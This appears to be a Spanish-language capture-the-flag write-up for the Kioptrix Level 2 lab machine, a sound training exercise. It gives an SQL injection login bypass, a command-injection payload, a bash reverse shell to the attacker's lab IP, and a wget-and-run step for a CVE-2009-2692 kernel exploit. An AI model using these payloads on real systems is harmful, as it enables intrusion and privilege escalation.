# Kioptrix Level 2 — Writeup

**Dificultad:** Principiante-Intermedio  
**SO objetivo:** CentOS 4.5 (Kernel 2.6.9-55.EL)  
**CVEs:** CVE-2009-2692 (sock_sendpage)  
**Técnicas:** SQL Injection, Command Injection, Reverse Shell, Kernel Exploit  

## Resumen

Vector de entrada: SQLi en login → command injection en formulario ping → reverse shell como apache → CVE-2009-2692 (sock_sendpage/sendpage3) → root.

## Entorno

| Dato | Valor |
|------|-------|
| IP objetivo | 192.168.56.103 |
| IP atacante | 192.168.56.101 |
| OS objetivo | CentOS 4.5 Final |
| Kernel | 2.6.9-55.EL i686 |

## 1. SQL Injection

Payload: usuario `admin'#`, contraseña cualquiera.  
El `#` comenta la verificación de contraseña en la query MySQL.

## 2. Command Injection

El formulario de ping no sanitiza el input.  
Payload: `192.168.56.101;id` → RCE como apache (uid=48).

## 3. Reverse Shell

```bash
nc -lvnp 4444
curl -s http://192.168.56.103/pingit.php -b /tmp/k2.txt \
  --data-urlencode "ip=;bash -i >& /dev/tcp/192.168.56.101/4444 0>&1" \
  --data "submit=submit"
```

## 4. Escalada de Privilegios — CVE-2009-2692

Kernel 2.6.9 sin mmap_min_addr permite mapear la página nula.  
Exploit: sendpage3 (ExploitDB 9641).

```bash
wget http://192.168.56.101:8080/exploit.c -O /tmp/exploit.c
gcc -o /tmp/exploit /tmp/exploit.c
/tmp/exploit
```

Resultado: `uid=0(root) gid=0(root)`

## Referencias

- https://www.exploit-db.com/exploits/9641
- https://nvd.nist.gov/vuln/detail/CVE-2009-2692
- https://www.vulnhub.com/entry/kioptrix-level-11-2,23/
